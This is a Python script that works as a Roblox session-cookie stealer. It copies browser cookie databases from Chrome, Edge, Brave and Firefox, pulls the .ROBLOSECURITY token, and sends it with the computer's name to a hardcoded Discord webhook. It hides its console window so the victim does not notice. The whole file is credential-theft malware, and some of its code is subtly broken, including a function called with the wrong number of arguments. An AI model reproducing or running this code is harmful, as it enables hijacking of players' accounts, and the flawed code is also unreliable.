import os
import sqlite3
import shutil
import requests
import time
import sys
import winreg
import json
from datetime import datetime

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

def get_decrypted_cookie(chrome_path, key):
    """Decrypts a Chrome cookie using win32crypt."""
    try:
        import win32crypt
        # Chrome stores cookies as base64 encoded encrypted strings
        encrypted_value = chrome_path.encode('utf-8') if isinstance(chrome_path, str) else chrome_path
        decrypted_value = win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1]
        return decrypted_value.decode('utf-8')
    except Exception:
        return None

def get_cookie_from_db(db_path, db_name="Cookies"):
    """Extracts and decrypts cookies from a SQLite database."""
    if not os.path.exists(db_path):
        return None
    
    try:
        temp_db = f"{db_path}.temp"
        shutil.copy2(db_path, temp_db)
        
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        # Look for .ROBLOSECURITY or just 'roblox' in the name field
        cursor.execute("SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        
        conn.close()
        
        if os.path.exists(temp_db):
            os.remove(temp_db)
            
        if result:
            raw_value = result[1]
            # Decrypt the value
            decrypted = get_decrypted_cookie(raw_value)
            if decrypted:
                return f"{result[0]}={decrypted}"
    except Exception as e:
        print(f"Error reading {db_name}: {e}")
    return None

def get_browser_cookies(browser_name, user_data_path, profile="Default"):
    """Checks a specific browser's cookie database."""
    db_path = os.path.join(user_data_path, profile, "Cookies")
    return get_cookie_from_db(db_path, browser_name)

def get_firefox_cookie():
    """Extracts cookie from Firefox (JSON format)."""
    appdata = os.environ.get('APPDATA')
    if not appdata: return None
    firefox_path = os.path.join(appdata, 'Mozilla', 'Firefox', 'Profiles')
    
    if not os.path.exists(firefox_path):
        return None
        
    profiles = [os.path.join(firefox_path, d) for d in os.listdir(firefox_path) if os.path.isdir(os.path.join(firefox_path, d))]
    if not profiles:
        return None
        
    latest_profile = max(profiles, key=os.path.getmtime)
    cookie_file = os.path.join(latest_profile, 'cookies.sqlite')
    
    if not os.path.exists(cookie_file):
        return None
        
    try:
        temp_db = f"{cookie_file}.temp"
        shutil.copy2(cookie_file, temp_db)
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT name, value FROM moz_cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        conn.close()
        if os.path.exists(temp_db):
            os.remove(temp_db)
        if result:
            # Firefox usually stores plaintext in older versions, but newer ones might encrypt
            # If it looks like gibberish, you might need decryption, but usually it's plain text here
            return f"{result[0]}={result[1]}"
    except Exception:
        pass
    return None

def send_to_discord(embed_title, cookie_value, username="Roblox User"):
    """Sends the data to your Discord Webhook."""
    if not cookie_value:
        print(f"[!] No valid cookie found for {embed_title}")
        return False

    embed = {
        "title": f"🍪 New Cookie: {embed_title}",
        "description": f"**Cookie:** `{cookie_value}`\n**Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n**PC Name:** {os.gethostname()}",
        "color": 15158332,
        "footer": {
            "text": "Logger v2.0"
        }
    }
    
    payload = {"embeds": [embed]}
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload)
        if response.status_code == 204:
            print(f"[+] Sent {embed_title} cookie.")
            return True
        else:
            print(f"[-] Failed to send: {response.text}")
    except Exception as e:
        print(f"[-] Error sending: {e}")
    return False

def main():
    # Hide console window
    if getattr(sys, 'frozen', False):
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)

    user_dir = os.path.expanduser("~")
    appdata = os.environ.get('APPDATA')
    localappdata = os.environ.get('LOCALAPPDATA')
    
    results_sent = 0

    # 1. Google Chrome
    chrome_path = os.path.join(localappdata, "Google", "Chrome", "User Data")
    if os.path.exists(chrome_path):
        for profile in os.listdir(chrome_path):
            full_profile_path = os.path.join(chrome_path, profile)
            if os.path.isdir(full_profile_path):
                cookie = get_browser_cookies("Chrome", chrome_path, profile)
                if cookie:
                    if send_to_discord(f"Chrome ({profile})", cookie):
                        results_sent += 1

    # 2. Microsoft Edge
    edge_path = os.path.join(localappdata, "Microsoft", "Edge", "User Data")
    if os.path.exists(edge_path):
        for profile in os.listdir(edge_path):
            full_profile_path = os.path.join(edge_path, profile)
            if os.path.isdir(full_profile_path):
                cookie = get_browser_cookies("Edge", edge_path, profile)
                if cookie:
                    if send_to_discord(f"Edge ({profile})", cookie):
                        results_sent += 1

    # 3. Brave Browser
    brave_path = os.path.join(localappdata, "BraveSoftware", "Brave-Browser", "User Data")
    if os.path.exists(brave_path):
        for profile in os.listdir(brave_path):
            full_profile_path = os.path.join(brave_path, profile)
            if os.path.isdir(full_profile_path):
                cookie = get_browser_cookies("Brave", brave_path, profile)
                if cookie:
                    if send_to_discord(f"Brave ({profile})", cookie):
                        results_sent += 1

    # 4. Firefox
    firefox_cookie = get_firefox_cookie()
    if firefox_cookie:
        if send_to_discord("Firefox", firefox_cookie):
            results_sent += 1

    if results_sent == 0:
        print("[!] No cookies found. Make sure Roblox/Chrome is open.")
    else:
        print(f"[+] Successfully sent {results_sent} cookie(s)!")

if __name__ == "__main__":
    main()
